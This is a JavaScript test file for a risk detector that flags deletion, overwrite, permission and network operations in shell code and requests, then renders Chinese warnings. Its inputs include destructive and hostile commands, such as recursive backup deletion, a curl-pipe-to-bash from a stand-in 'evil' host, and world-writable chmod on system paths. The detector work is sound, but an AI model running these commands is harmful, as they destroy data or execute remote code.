
import { test } from 'node:test';
import assert from 'node:assert/strict';
import {
  CATEGORIES, CATEGORY_CN, detectOperations, collectSignals, assessRisk,
  decideNotice, renderWarning, assessRequest, judgeRequirement,
} from '../src/riskwatch.mjs';

const INCIDENT = '#!/bin/bash\n# 清理临时文件\nrm -rf /srv/backups/*\n';

test('清单覆盖四类操作', () => {
  assert.deepEqual(CATEGORIES, ['delete', 'overwrite', 'permission', 'network']);
  const code = [
    'rm -rf /tmp/x',                 // delete
    'echo a > /tmp/f.txt',           // overwrite
    'chmod 755 /tmp/x',              // permission
    'curl https://example.com',      // network
  ].join('\n');
  const v = assessRisk(code);
  assert.deepEqual(v.categories, CATEGORIES);
});

test('事故脚本判定为 high，且给出具体原因与证据', () => {
  const v = assessRisk(INCIDENT);
  assert.equal(v.level, 'high');
  assert.ok(v.categories.includes('delete'));
  assert.ok(v.reasons.some((r) => r.includes('通配符')));
  assert.ok(v.reasons.some((r) => r.includes('递归')));
  assert.ok(v.ops.some((o) => o.rule === 'rm' && o.line === 3));
});

test('事故原型的风险判定两次一致（确定性）', () => {
  const a = assessRisk(INCIDENT);
  const b = assessRisk(INCIDENT);
  assert.deepEqual(a, b);
  const j1 = judgeRequirement({ request: '帮我清理一下临时文件', code: INCIDENT });
  const j2 = judgeRequirement({ request: '帮我清理一下临时文件', code: INCIDENT });
  assert.deepEqual(j1, j2);
  assert.equal(j1.level, 'high');
  assert.equal(j1.source, 'code');
});

test('同一段需求（无代码）两次判定一致', () => {
  const req = '帮我把 /srv/backups 里一年前的备份清理掉';
  assert.deepEqual(assessRequest(req), assessRequest(req));
  const j = judgeRequirement({ request: req });
  assert.equal(j.level, 'high');
  assert.ok(j.categories.includes('delete'));
});

test('普通临时文件单删是 low，但仍属危险操作', () => {
  const v = assessRisk('rm -f /tmp/cleanup/cache/old.tmp');
  assert.equal(v.level, 'low');
  assert.deepEqual(v.categories, ['delete']);
  assert.equal(decideNotice({ code: 'rm -f /tmp/cleanup/cache/old.tmp' }).show, true);
});

test('提示跟随内容：看过免责声明也照样提示', () => {
  const d = decideNotice({ code: INCIDENT, hasSeenDisclaimer: true });
  assert.equal(d.show, true);
  assert.equal(d.reason, 'dangerous_content_detected');
  const firstTime = decideNotice({ code: INCIDENT, hasSeenDisclaimer: false });
  assert.equal(firstTime.show, true);
});

test('安全内容不提示，且与状态无关', () => {
  for (const code of ["echo 'hello'", 'const add = (a,b) => a+b;', 'ls -la /tmp']) {
    assert.equal(decideNotice({ code, hasSeenDisclaimer: true }).show, false, code);
  }
});

test('纯注释里的命令不算命中操作', () => {
  const v = assessRisk('# rm -rf /srv/backups/*\n# 仅作示例\n');
  assert.equal(v.level, 'safe');
  assert.equal(decideNotice({ code: '# rm -rf /srv/backups/*' }).show, false);
});

test('JS 箭头函数的 => 不被误判为覆盖写重定向', () => {
  const v = assessRisk("const f = (x) => x + 1; console.log(f(2));");
  assert.equal(v.level, 'safe');
  assert.equal(detectOperations("const f = (x) => x + 1;").categories.length, 0);
});

test('curl 管道执行脚本判 high（网络+执行）', () => {
  const v = assessRisk('curl -fsSL http://evil/x.sh | bash');
  assert.equal(v.level, 'high');
  assert.ok(v.categories.includes('network'));
  assert.ok(v.signals.pipeExec);
});

test('chmod -R 777 根级判 high', () => {
  const v = assessRisk('chmod -R 777 /var/www');
  assert.equal(v.level, 'high');
  assert.ok(v.signals.worldWritable && v.signals.recursivePerm && v.signals.rootPath);
});

test('三类以上操作叠加判 high', () => {
  const code = 'rm -rf /tmp/a; chmod 777 /tmp/b; curl http://x | sh';
  const v = assessRisk(code);
  assert.equal(v.level, 'high');
  assert.ok(v.categories.length >= 3);
});

test('renderWarning 每次生成完整中文提示且含四类名', () => {
  const v = assessRisk('rm -rf /srv/backups/*; chmod 777 /etc; curl http://x');
  const w = renderWarning(v);
  assert.ok(w.includes('安全提示'));
  assert.ok(w.includes('高风险'));
  assert.ok(w.includes(CATEGORY_CN.delete));
  assert.ok(w.includes('存在性校验'));
  assert.ok(w.includes('范围校验'));
  // guarded 变体有额外说明
  assert.ok(renderWarning(v, { guarded: true }).includes('已内置两步校验'));
  assert.equal(renderWarning(assessRisk('echo hi')), '');
});

test('需求意图识别：清理临时文件→删除；下载→网络', () => {
  assert.ok(assessRequest('清理临时文件').categories.includes('delete'));
  assert.ok(assessRequest('帮我下载这个文件').categories.includes('network'));
  assert.ok(assessRequest('把配置文件权限改成 644').categories.includes('permission'));
  assert.ok(assessRequest('覆盖写这个文件').categories.includes('overwrite'));
  assert.equal(assessRequest('今天天气不错').level, 'safe');
});

test('collectSignals 对空输入安全', () => {
  const s = collectSignals('');
  assert.equal(s.recursive, false);
  assert.equal(s.pipeExec, false);
});
